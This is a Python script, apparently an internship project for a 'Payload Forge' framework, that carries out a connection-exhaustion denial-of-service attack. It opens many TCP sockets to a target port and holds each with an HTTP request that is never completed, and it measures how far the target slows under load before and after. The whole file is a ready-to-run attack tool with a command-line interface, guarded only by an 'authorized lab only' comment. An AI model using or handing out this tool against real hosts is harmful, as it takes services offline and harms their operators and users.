#!/usr/bin/env python3
"""
Connection-exhaustion DoS payload  (Python, no Metasploit)
----------------------------------------------------------
Opens many concurrent TCP sockets against a target service and holds them with
partial requests to exhaust its connection capacity, measuring the target's
response latency BEFORE, UNDER, and AFTER load so the impact is evidenced, not
assumed.

AUTHORIZED, ISOLATED LAB ONLY. Point this only at a host you own and control.

Standalone:
    python3 dos_flood.py --target 192.168.56.10 --port 3389 --seconds 8 --workers 150

It is also called by the Payload Forge framework (app.py -> py_dos).

Author: Shikha S | Internship project — Phase 2
"""
import argparse
import socket
import time


def probe(host, port, timeout=2.0):
    """Return (reachable: bool, latency_ms: float|None)."""
    t0 = time.time()
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.close()
        return True, round((time.time() - t0) * 1000, 1)
    except Exception:
        return False, None


def run(target, port, seconds=8, workers=150):
    lines = [f"[*] Python connection-exhaustion DoS -> {target}:{port}"]
    up0, ms0 = probe(target, port)
    lines.append("[*] baseline: " + (f"OPEN ({ms0} ms)" if up0 else "unreachable — service may be down"))
    if not up0:
        lines.append("[-] target port closed; nothing to exhaust")
        return "\n".join(lines), False

    socks, opened, refused = [], 0, 0
    t_end = time.time() + seconds
    while time.time() < t_end and len(socks) < workers:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((target, int(port)))
            try:
                s.send(b"GET / HTTP/1.1\r\nHost: x\r\n")   # partial request, never completed
            except Exception:
                pass
            socks.append(s)
            opened += 1
        except Exception:
            refused += 1

    up_load, ms_load = probe(target, port, timeout=3)
    for s in socks:
        try:
            s.close()
        except Exception:
            pass
    time.sleep(1.5)
    up1, ms1 = probe(target, port)

    degraded = (not up_load) or (ms_load and ms0 and ms_load > ms0 * 1.5)
    lines.append(f"[*] flooded {opened} concurrent sockets over {seconds}s ({refused} refused)")
    if not up_load:
        lines.append("[+] under load: UNREACHABLE — service saturated")
    else:
        tag = f"(DEGRADED, {round(ms_load / ms0, 1)}x slower)" if degraded else "(nominal)"
        lines.append(f"[+] under load: {ms_load} ms {tag}")
    lines.append("[*] post-attack recovery: " + (f"OPEN ({ms1} ms)" if up1 else "still recovering"))
    return "\n".join(lines), opened > 0


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Connection-exhaustion DoS (authorized lab only)")
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=3389)
    ap.add_argument("--seconds", type=int, default=8)
    ap.add_argument("--workers", type=int, default=150)
    a = ap.parse_args()
    report, ok = run(a.target, a.port, a.seconds, a.workers)
    print(report)
    raise SystemExit(0 if ok else 1)
